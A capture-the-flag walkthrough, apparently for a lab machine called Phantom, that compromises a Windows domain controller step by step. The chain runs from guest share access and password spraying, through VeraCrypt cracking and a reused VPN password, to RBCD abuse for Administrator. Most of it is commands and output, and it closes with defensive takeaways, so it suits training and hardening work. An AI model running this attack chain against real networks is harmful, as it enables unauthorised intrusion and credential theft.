---
title: "Phantom"
slug: "phantom"
toc:
  - id: "reconnaissance"
    label: "Reconnaissance"
  - id: "guest-access-and-the-public-share"
    label: "Guest Access and the Public Share"
  - id: "user-enumeration-and-password-spray"
    label: "User Enumeration and Password Spray"
  - id: "looting-the-departments-share"
    label: "Looting the Departments Share"
  - id: "cracking-the-veracrypt-backup"
    label: "Cracking the VeraCrypt Backup"
  - id: "vyos-configuration-and-credential-reuse"
    label: "VyOS Configuration and Credential Reuse"
  - id: "user-flag"
    label: "User Flag"
  - id: "privilege-escalation"
    label: "Privilege Escalation"
  - id: "root-flag"
    label: "Root Flag"
  - id: "key-takeaways"
    label: "Key Takeaways"
---

## Reconnaissance

I scanned all TCP ports on the target with version detection.

```
$ nmap 10.129.234.63 -p- --min-rate=3000 --max-retries=3 -T4 -Pn -sCV
Starting Nmap 7.991 ( https://nmap.org ) at 2026-11-21 23:44 +0000
Nmap scan report for 10.129.234.63
Host is up (0.045s latency).
Not shown: 65515 filtered tcp ports (no-response)
PORT      STATE SERVICE       VERSION
53/tcp    open  domain        Simple DNS Plus
88/tcp    open  kerberos-sec  Microsoft Windows Kerberos (server time: 2026-11-21 23:45:41Z)
135/tcp   open  msrpc         Microsoft Windows RPC
139/tcp   open  netbios-ssn   Microsoft Windows netbios-ssn
389/tcp   open  ldap          Microsoft Windows Active Directory LDAP (Domain: phantom.vl, Site: Default-First-Site-Name)
445/tcp   open  microsoft-ds?
464/tcp   open  kpasswd5?
593/tcp   open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
636/tcp   open  tcpwrapped
3268/tcp  open  ldap          Microsoft Windows Active Directory LDAP (Domain: phantom.vl, Site: Default-First-Site-Name)
3269/tcp  open  tcpwrapped
3389/tcp  open  ms-wbt-server Microsoft Terminal Services
| ssl-cert: Subject: commonName=DC.phantom.vl
| Not valid before: 2026-11-20T23:42:11
|_Not valid after:  2027-05-22T23:42:11
| rdp-ntlm-info:
|   Target_Name: PHANTOM
|   NetBIOS_Domain_Name: PHANTOM
|   NetBIOS_Computer_Name: DC
|   DNS_Domain_Name: phantom.vl
|   DNS_Computer_Name: DC.phantom.vl
|   DNS_Tree_Name: phantom.vl
|   Product_Version: 10.0.20348
|_  System_Time: 2026-11-21T23:46:30+00:00
|_ssl-date: 2026-11-21T23:46:50+00:00; +2s from scanner time.
5985/tcp  open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-server-header: Microsoft-HTTPAPI/2.0
|_http-title: Not Found
9389/tcp  open  mc-nmf        .NET Message Framing
49664/tcp open  msrpc         Microsoft Windows RPC
49667/tcp open  msrpc         Microsoft Windows RPC
57467/tcp open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
57468/tcp open  msrpc         Microsoft Windows RPC
57474/tcp open  msrpc         Microsoft Windows RPC
62102/tcp open  msrpc         Microsoft Windows RPC
Service Info: Host: DC; OS: Windows; CPE: cpe:/o:microsoft:windows

Host script results:
| smb2-security-mode:
|   3.1.1:
|_    Message signing enabled and required
|_clock-skew: mean: 1s, deviation: 0s, median: 0s
| smb2-time:
|   date: 2026-11-21T23:46:33
|_  start_date: N/A

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 142.74 seconds
```

> **Note:** This is the domain controller for `phantom.vl`, a Windows Server 2022 box with the usual AD services plus RDP and WinRM.

I added the domain and DC hostnames to my hosts file.

```
$ echo '10.129.234.63    phantom.vl dc.phantom.vl' | sudo tee -a /etc/hosts
```

## Guest Access and the Public Share

I first tried a null session, but share enumeration was denied.

```
$ nxc smb dc.phantom.vl -u '' -p '' --shares
SMB         10.129.234.63   445    DC               [*] Windows Server 2022 Build 20348 x64 (name:DC) (domain:phantom.vl) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.129.234.63   445    DC               [+] phantom.vl\:
SMB         10.129.234.63   445    DC               [-] Error enumerating shares: STATUS_ACCESS_DENIED
```

The guest account, however, could enumerate them, and `Public` was readable.

```
$ nxc smb dc.phantom.vl -u 'guest' -p '' --shares
SMB         10.129.234.63   445    DC               [*] Windows Server 2022 Build 20348 x64 (name:DC) (domain:phantom.vl) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.129.234.63   445    DC               [+] phantom.vl\guest:
SMB         10.129.234.63   445    DC               [*] Enumerated shares
SMB         10.129.234.63   445    DC               Share           Permissions     Remark
SMB         10.129.234.63   445    DC               -----           -----------     ------
SMB         10.129.234.63   445    DC               ADMIN$                          Remote Admin
SMB         10.129.234.63   445    DC               C$                              Default share
SMB         10.129.234.63   445    DC               Departments Share
SMB         10.129.234.63   445    DC               IPC$            READ            Remote IPC
SMB         10.129.234.63   445    DC               NETLOGON                        Logon server share
SMB         10.129.234.63   445    DC               Public          READ
SMB         10.129.234.63   445    DC               SYSVOL                          Logon server share
```

The `Public` share contained a tech-support email, which I downloaded.

```
$ smbclient -U "guest%" \\\\dc.phantom.vl\\Public
Try "help" to get a list of possible commands.
smb: \> ls
  .                                   D        0  Thu Jul 11 15:03:14 2024
  ..                                DHS        0  Thu Aug 14 11:55:49 2025
  tech_support_email.eml              A    14565  Sat Jul  6 16:08:43 2024

		6127103 blocks of size 4096. 1471423 blocks available
smb: \> get tech_support_email.eml
getting file \tech_support_email.eml of size 14565 as tech_support_email.eml (111.1 KiloBytes/sec) (average 111.1 KiloBytes/sec)
```

The email had a base64-encoded PDF attachment, a welcome template.

```
$ cat tech_support_email.eml
Content-Type: multipart/mixed; boundary="===============6932979162079994354=="
MIME-Version: 1.0
From: alucas@phantom.vl
To: techsupport@phantom.vl
Date: Sat, 06 Jul 2024 12:02:39 -0000
Subject: New Welcome Email Template for New Employees

--===============6932979162079994354==
Content-Type: text/plain; charset="us-ascii"
MIME-Version: 1.0
Content-Transfer-Encoding: 7bit


Dear Tech Support Team,

I have finished the new welcome email template for onboarding new employees.

Please find attached the example template. Kindly start using this template for all new employees.

Best regards,
Anthony Lucas

--===============6932979162079994354==
Content-Type: application/pdf
MIME-Version: 1.0
Content-Transfer-Encoding: base64
Content-Disposition: attachment; filename="welcome_template.pdf"

JVBERi0xLjcKJcOkw7zDtsOfCjIgMCBvYmoKPDwvTGVuZ3RoIDMgMCBSL0ZpbHRlci9GbGF0ZURl
<SNIP>
--===============6932979162079994354==--
```

I decoded the attachment back into the welcome PDF.

```
$ echo "JVBERi0xLjcKJcOkw7zDtsOfCjIgMCBvYmoKPDwvTGVuZ3RoIDMgMCBSL0ZpbHRlci9GbGF0ZURl<SNIP>" | base64 -d > welcome_template.pdf
```

Opening the PDF revealed a welcome letter with the default onboarding password `Ph4nt0m@5t4rt!`.

[![The decoded welcome_template.pdf showing the default onboarding password Ph4nt0m@5t4rt!](/images/walkthroughs/phantom/welcome-pdf.png)](/images/walkthroughs/phantom/welcome-pdf.png)

> **Note:** The template discloses the default onboarding password, `Ph4nt0m@5t4rt!`. I will spray it across the user list to find an account that never changed it.

## User Enumeration and Password Spray

Guest couldn't read the user list directly.

```
$ nxc smb dc.phantom.vl -u 'guest' -p '' --users
SMB         10.129.234.63   445    DC               [*] Windows Server 2022 Build 20348 x64 (name:DC) (domain:phantom.vl) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.129.234.63   445    DC               [+] phantom.vl\guest:
```

But I was able to enumerate the domain accounts through RID brute-forcing using the guest session.

```
$ nxc smb dc.phantom.vl -u 'guest' -p '' --rid-brute
SMB         10.129.234.63   445    DC               [*] Windows Server 2022 Build 20348 x64 (name:DC) (domain:phantom.vl) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.129.234.63   445    DC               [+] phantom.vl\guest:
SMB         10.129.234.63   445    DC               498: PHANTOM\Enterprise Read-only Domain Controllers (SidTypeGroup)
SMB         10.129.234.63   445    DC               500: PHANTOM\Administrator (SidTypeUser)
SMB         10.129.234.63   445    DC               501: PHANTOM\Guest (SidTypeUser)
SMB         10.129.234.63   445    DC               502: PHANTOM\krbtgt (SidTypeUser)
<SNIP>
```

I extracted just the usernames into users.txt.

```
$ nxc smb dc.phantom.vl -u 'guest' -p '' --rid-brute | grep SidTypeUser | awk -F '\' '{print $2}' | awk -F ' ' '{print $1}' > users.txt
```

Spraying the default password from the PDF across the user list hit `ibryant`.

```
$ nxc smb dc.phantom.vl -u users.txt -p 'Ph4nt0m@5t4rt!' --continue-on-success | grep -v [-]
SMB                      10.129.234.63   445    DC               [*] Windows Server 2022 Build 20348 x64 (name:DC) (domain:phantom.vl) (signing:True) (SMBv1:None) (Null Auth:True)
SMB                      10.129.234.63   445    DC               [+] phantom.vl\ibryant:Ph4nt0m@5t4rt!
```

With valid credentials I collected the domain data with BloodHound.

```
$ bloodhound-ce-python -u ibryant -p 'Ph4nt0m@5t4rt!' -d phantom.vl -ns 10.129.234.63 --dns-tcp --zip -c all
INFO: BloodHound.py for BloodHound Community Edition
INFO: Found AD domain: phantom.vl
INFO: Getting TGT for user
INFO: Connecting to LDAP server: dc.phantom.vl
INFO: Testing resolved hostname connectivity dead:beef::f0fc:82c0:4e55:38d0
INFO: Trying LDAP connection to dead:beef::f0fc:82c0:4e55:38d0
INFO: Found 1 domains
INFO: Found 1 domains in the forest
INFO: Found 1 computers
INFO: Connecting to LDAP server: dc.phantom.vl
INFO: Testing resolved hostname connectivity dead:beef::f0fc:82c0:4e55:38d0
INFO: Trying LDAP connection to dead:beef::f0fc:82c0:4e55:38d0
INFO: Found 30 users
INFO: Found 61 groups
INFO: Found 2 gpos
INFO: Found 5 ous
INFO: Found 19 containers
INFO: Found 0 trusts
INFO: Starting computer enumeration with 10 workers
INFO: Querying computer: DC.phantom.vl
INFO: Done in 00M 11S
INFO: Compressing output into 20261122001051_bloodhound.zip
```

## Looting the Departments Share

Re-checking the shares as `ibryant`, the `Departments Share` was now readable.

```
$ nxc smb dc.phantom.vl -u ibryant -p 'Ph4nt0m@5t4rt!' --shares
SMB         10.129.234.63   445    DC               [*] Windows Server 2022 Build 20348 x64 (name:DC) (domain:phantom.vl) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.129.234.63   445    DC               [+] phantom.vl\ibryant:Ph4nt0m@5t4rt!
SMB         10.129.234.63   445    DC               [*] Enumerated shares
SMB         10.129.234.63   445    DC               Share           Permissions     Remark
SMB         10.129.234.63   445    DC               -----           -----------     ------
SMB         10.129.234.63   445    DC               ADMIN$                          Remote Admin
SMB         10.129.234.63   445    DC               C$                              Default share
SMB         10.129.234.63   445    DC               Departments Share READ
SMB         10.129.234.63   445    DC               IPC$            READ            Remote IPC
SMB         10.129.234.63   445    DC               NETLOGON        READ            Logon server share
SMB         10.129.234.63   445    DC               Public          READ
SMB         10.129.234.63   445    DC               SYSVOL          READ            Logon server share
```

I mounted it locally to browse the contents.

```
$ sudo mount -t cifs //dc.phantom.vl/'Departments Share' smb/ -o username='ibryant',password='Ph4nt0m@5t4rt!'
```

A tree of the share showed department folders and an IT backup directory.

```
$ tree smb/
smb/
├── Finance
│   ├── Expense_Reports.pdf
│   ├── Invoice-Template.pdf
│   └── TaxForm.pdf
├── HR
│   ├── Employee-Emergency-Contact-Form.pdf
│   ├── EmployeeHandbook.pdf
│   ├── Health_Safety_Information.pdf
│   └── NDA_Template.pdf
└── IT
    ├── Backup
    │   └── IT_BACKUP_201123.hc
    ├── mRemoteNG-Installer-1.76.20.24615.msi
    ├── TeamViewerQS_x64.exe
    ├── TeamViewer_Setup_x64.exe
    ├── veracrypt-1.26.7-Ubuntu-22.04-amd64.deb
    └── Wireshark-4.2.5-x64.exe

5 directories, 13 files
```

The backup file had no recognizable type.

```
$ file smb/IT/Backup/IT_BACKUP_201123.hc
smb/IT/Backup/IT_BACKUP_201123.hc: data
```

## Cracking the VeraCrypt Backup

A search on the `.hc` extension identified it as a VeraCrypt encrypted container, matching the VeraCrypt installer in the IT folder.

[![A search result identifying a .hc file as a VeraCrypt encrypted container](/images/walkthroughs/phantom/hc-veracrypt-reference.png)](/images/walkthroughs/phantom/hc-veracrypt-reference.png)

> **Note:** VeraCrypt volumes have no recognizable header, which is why `file` calls it data. The first 512 bytes are the encrypted volume header, and hashcat mode 13723 brute-forces the passphrase against them.

I used dd to extract the first 512 bytes as the volume header.

```
$ dd if=smb/IT/Backup/IT_BACKUP_201123.hc of=header.bin bs=512 count=1
1+0 records in
1+0 records out
512 bytes copied, 0.0276887 s, 18.5 kB/s
```

I built a small wordlist of likely company passwords.

```
$ echo -e "phantom\nphantom202\nphantom2021\nphantom2022\nphantom2023\nphantom2024\nphantom2025" > words.txt
```

Then I expanded it with the d3ad0ne rule set to cover common mutations.

```
$ hashcat -r /usr/share/hashcat/rules/d3ad0ne.rule words.txt --stdout > wordlist.txt
```

hashcat cracked the volume header in mode 13723 and recovered the password.

```
$ hashcat -m 13723 header.bin wordlist.txt
<SNIP>
header.bin:Phantom2023!
<SNIP>
```

I mounted the volume with VeraCrypt using the cracked password.

```
$ mkdir drive && sudo veracrypt --mount smb/IT/Backup/IT_BACKUP_201123.hc drive/
Enter password for /home/pwndalf/Documents/HTB/Machines/Phantom/smb/IT/Backup/IT_BACKUP_201123.hc:
Enter PIM for /home/pwndalf/Documents/HTB/Machines/Phantom/smb/IT/Backup/IT_BACKUP_201123.hc:
Enter keyfile [none]:
Protect hidden volume (if any)? (y=Yes/n=No) [No]:
```

The volume contained infrastructure backups, including a VyOS router archive.

```
$ tree drive/
drive/
├── $RECYCLE.BIN
│   └── desktop.ini
├── azure_vms_0805.json
├── azure_vms_1023.json
├── azure_vms_1104.json
├── azure_vms_1123.json
├── splunk_logs_1003
├── splunk_logs_1102
├── splunk_logs1203
├── System Volume Information
│   └── WPSettings.dat
├── ticketing_system_backup.zip
└── vyos_backup.tar.gz

3 directories, 11 files
```

## VyOS Configuration and Credential Reuse

I extracted the VyOS backup archive.

```
$ mkdir vyos_backup && tar -xf drive/vyos_backup.tar.gz -C vyos_backup 2>/dev/null
```

Listing the `config` directory showed the router's boot configuration.

```
$ ls -la vyos_backup/config/
total 44
drwxrwxr-x  7 pwndalf pwndalf  4096 Jul  6  2024 .
drwxr-xr-x 13 pwndalf pwndalf  4096 Jul  6  2024 ..
drwxrwxr-x  2 pwndalf pwndalf  4096 Jul  6  2024 archive
drwxrwxr-x  2 pwndalf pwndalf  4096 Jul  6  2024 auth
-rw-rw----  1 pwndalf pwndalf 10705 Jul  6  2024 config.boot
drwxrwxr-x  2 pwndalf pwndalf  4096 Jul  6  2024 scripts
drwxrwxr-x  2 pwndalf pwndalf  4096 Jul  6  2024 support
drwxrwxr-x  2 pwndalf pwndalf  4096 Jul  6  2024 user-data
-rw-r--r--  1 pwndalf pwndalf     0 Jul  6  2024 .vyatta_config
-rw-r--r--  1 pwndalf pwndalf   174 Jul  6  2024 vyos-activate.log
```

The SSTP VPN section of the config stored a local user's password in cleartext.

```
$ cat vyos_backup/config/config.boot
<SNIP>
vpn {
    sstp {
        authentication {
            local-users {
                username lstanley {
                    password "gB6XTcqVP5MlP7Rc"
                }
            }
            mode "local"
        }
        client-ip-pool SSTP-POOL {
            range "10.0.0.2-10.0.0.100"
        }
        default-pool "SSTP-POOL"
        gateway-address "10.0.0.1"
        ssl {
            ca-certificate "CA"
            certificate "Server"
        }
    }
}
<SNIP>
```

Spraying that password against the user list hit the `svc_sspr` service account.

```
$ nxc smb dc.phantom.vl -u users.txt -p 'gB6XTcqVP5MlP7Rc' --continue-on-success | grep -v [-]
SMB                      10.129.234.63   445    DC               [*] Windows Server 2022 Build 20348 x64 (name:DC) (domain:phantom.vl) (signing:True) (SMBv1:None) (Null Auth:True)
SMB                      10.129.234.63   445    DC               [+] phantom.vl\svc_sspr:gB6XTcqVP5MlP7Rc
```

## User Flag

I logged in as `svc_sspr` over WinRM and read the user flag from its desktop.

```
$ evil-winrm -i dc.phantom.vl -u svc_sspr -p 'gB6XTcqVP5MlP7Rc'

Evil-WinRM shell v4.1

Info: Establishing connection to remote endpoint

Info: Connection successful
*Evil-WinRM* PS C:\Users\svc_sspr\Documents> cat ..\desktop\user.txt
1004************************d5c2
```

## Privilege Escalation

BloodHound showed `svc_sspr` holds `ForceChangePassword` over `rnichols`, `wsilva` and `crose`.

[![BloodHound graph showing svc_sspr with ForceChangePassword over rnichols, wsilva and crose](/images/walkthroughs/phantom/bh-forcechangepassword.png)](/images/walkthroughs/phantom/bh-forcechangepassword.png)

All three of those users are members of the `ICT Security` group.

[![BloodHound graph showing rnichols, wsilva and crose as MemberOf ICT Security](/images/walkthroughs/phantom/bh-ict-security-memberof.png)](/images/walkthroughs/phantom/bh-ict-security-memberof.png)

And `ICT Security` holds `AddAllowedToAct` over the domain controller itself.

[![BloodHound graph showing ICT Security with AddAllowedToAct over DC.phantom.vl](/images/walkthroughs/phantom/bh-addallowedtoact-dc.png)](/images/walkthroughs/phantom/bh-addallowedtoact-dc.png)

> **Note:** Because `rnichols` is in `ICT Security`, once I control it I can write the DC's `msDS-AllowedToActOnBehalfOfOtherIdentity` attribute and set up RBCD. With `MachineAccountQuota` at 0 I can't add a computer to delegate from, so I delegate from `rnichols`. As a user with no SPN, it needs S4U2self plus user-to-user (U2U) to forge the impersonation ticket.

I queried `MachineAccountQuota` and found it set to 0, so I could not add my own computer account.

```
$ nxc ldap dc.phantom.vl -u svc_sspr -p 'gB6XTcqVP5MlP7Rc' -M maq
LDAP        10.129.234.63   389    DC               [*] Windows Server 2022 Build 20348 (name:DC) (domain:phantom.vl) (signing:None) (channel binding:No TLS cert)
LDAP        10.129.234.63   389    DC               [+] phantom.vl\svc_sspr:gB6XTcqVP5MlP7Rc
MAQ         10.129.234.63   389    DC               [*] Getting the MachineAccountQuota
MAQ         10.129.234.63   389    DC               MachineAccountQuota: 0
```

Using `svc_sspr`'s ForceChangePassword right, I reset `rnichols`'s password.

```
$ bloodyad -u svc_sspr -p 'gB6XTcqVP5MlP7Rc' -d phantom.vl --host dc.phantom.vl set password rnichols 'Password123!'
[+] Password changed successfully!
```

I derived the NT hash of the password I had just set.

```
$ pypykatz crypto nt 'Password123!'
2b576acbe6bcfda7294d6bd18041b8fe
```

I requested a TGT for `rnichols` using that NT hash.

```
$ impacket-getTGT phantom.vl/rnichols -hashes :2b576acbe6bcfda7294d6bd18041b8fe -dc-ip 10.129.234.63
Impacket v0.13.1 - Copyright Fortra, LLC and its affiliated companies

[*] Saving ticket in rnichols.ccache
```

I used describeTicket from impacket tools to extract the session key the U2U request needs.

```
$ impacket-describeTicket rnichols.ccache
Impacket v0.13.1 - Copyright Fortra, LLC and its affiliated companies

[*] Number of credentials in cache: 1
[*] Parsing credential[0]:
[*] Ticket Session Key            : 7c95b3c4955b4944b964f896d368aebb
[*] User Name                     : rnichols
[*] User Realm                    : PHANTOM.VL
[*] Service Name                  : krbtgt/PHANTOM.VL
[*] Service Realm                 : PHANTOM.VL
[*] Start Time                    : 22/11/2026 16:43:40 PM
[*] End Time                      : 23/11/2026 02:43:40 AM
[*] RenewTill                     : 23/11/2026 16:43:37 PM
[*] Flags                         : (0x50e10000) forwardable, proxiable, renewable, initial, pre_authent, enc_pa_rep
[*] KeyType                       : rc4_hmac
[*] Base64(key)                   : fJWzxJVbSUS5ZPiW02iuuw==
[*] Decoding unencrypted data in credential[0]['ticket']:
[*]   Service Name                : krbtgt/PHANTOM.VL
[*]   Service Realm               : PHANTOM.VL
[*]   Encryption type             : aes256_cts_hmac_sha1_96 (etype 18)
[-] Could not find the correct encryption key! Ticket is encrypted with aes256_cts_hmac_sha1_96 (etype 18), but no keys/creds were supplied
```

I set `rnichols`'s NT hash to the session key, which the U2U request has to match.

```
$ impacket-changepasswd phantom.vl/rnichols@dc.phantom.vl -hashes :2b576acbe6bcfda7294d6bd18041b8fe -newhash :7c95b3c4955b4944b964f896d368aebb
Impacket v0.13.1 - Copyright Fortra, LLC and its affiliated companies

[*] Changing the password of phantom.vl\rnichols
[*] Connecting to DCE/RPC as phantom.vl\rnichols
[*] Password was changed successfully.
[!] User might need to change their password at next logon because we set hashes (unless password never expires is set).
```

I configured RBCD on the DC to trust `rnichols` to act on its behalf.

```
$ impacket-rbcd phantom.vl/rnichols -hashes :7c95b3c4955b4944b964f896d368aebb -dc-ip 10.129.234.63 -delegate-to DC$ -delegate-from rnichols -action write
Impacket v0.13.1 - Copyright Fortra, LLC and its affiliated companies

[*] Attribute msDS-AllowedToActOnBehalfOfOtherIdentity is empty
[*] Delegation rights modified successfully!
[*] rnichols can now impersonate users on DC$ via S4U2Proxy
[*] Accounts allowed to act on behalf of other identity:
[*]     rnichols     (S-1-5-21-4029599044-1972224926-2225194048-1112)
```

Then I requested a service ticket to the DC as `rnichols`, impersonating Administrator via S4U2self and U2U.

```
$ KRB5CCNAME=rnichols.ccache impacket-getST phantom.vl/rnichols -u2u -impersonate Administrator -spn cifs/dc.phantom.vl -no-pass -dc-ip 10.129.234.63
Impacket v0.13.1 - Copyright Fortra, LLC and its affiliated companies

[*] Impersonating Administrator
[*] Requesting S4U2self+U2U
[*] Requesting S4U2Proxy
[*] Saving ticket in Administrator@cifs_dc.phantom.vl@PHANTOM.VL.ccache
```

## Root Flag

I passed the Administrator ticket to wmiexec for a shell on the DC, and read the root flag.

```
$ KRB5CCNAME=Administrator@cifs_dc.phantom.vl@PHANTOM.VL.ccache impacket-wmiexec dc.phantom.vl -no-pass -k
Impacket v0.13.1 - Copyright Fortra, LLC and its affiliated companies

[*] SMBv3.0 dialect used
[!] Launching semi-interactive shell - Careful what you execute
[!] Press help for extra shell commands
C:\>whoami
phantom\administrator

C:\>type c:\users\administrator\desktop\root.txt
16ed************************1680
```

## Key Takeaways

**Guest access exposes the whole attack surface.** A read-only guest session listed the shares, pulled an onboarding email, and RID-brute-forced every username, and the welcome PDF inside carried the default password. Disable guest and null sessions on domain controllers, keep credential-bearing documents off world-readable shares, and force default passwords to change at first logon.

**Password reuse turns one backup into a domain foothold.** Cracking the VeraCrypt volume's weak passphrase exposed a VyOS config, and the VPN password stored there in cleartext also worked for a domain service account. Give backup volumes long random passphrases, keep device-config secrets hashed instead of cleartext, and never share a password between VPN and domain accounts.

**`MachineAccountQuota` at 0 does not stop RBCD.** A password-reset account reached a group with write access to the domain controller's delegation attribute, and because no new computer could be added, the attack delegated from an existing user with S4U2self and U2U instead. Scope and audit `ForceChangePassword` and delegation-attribute writes in BloodHound.
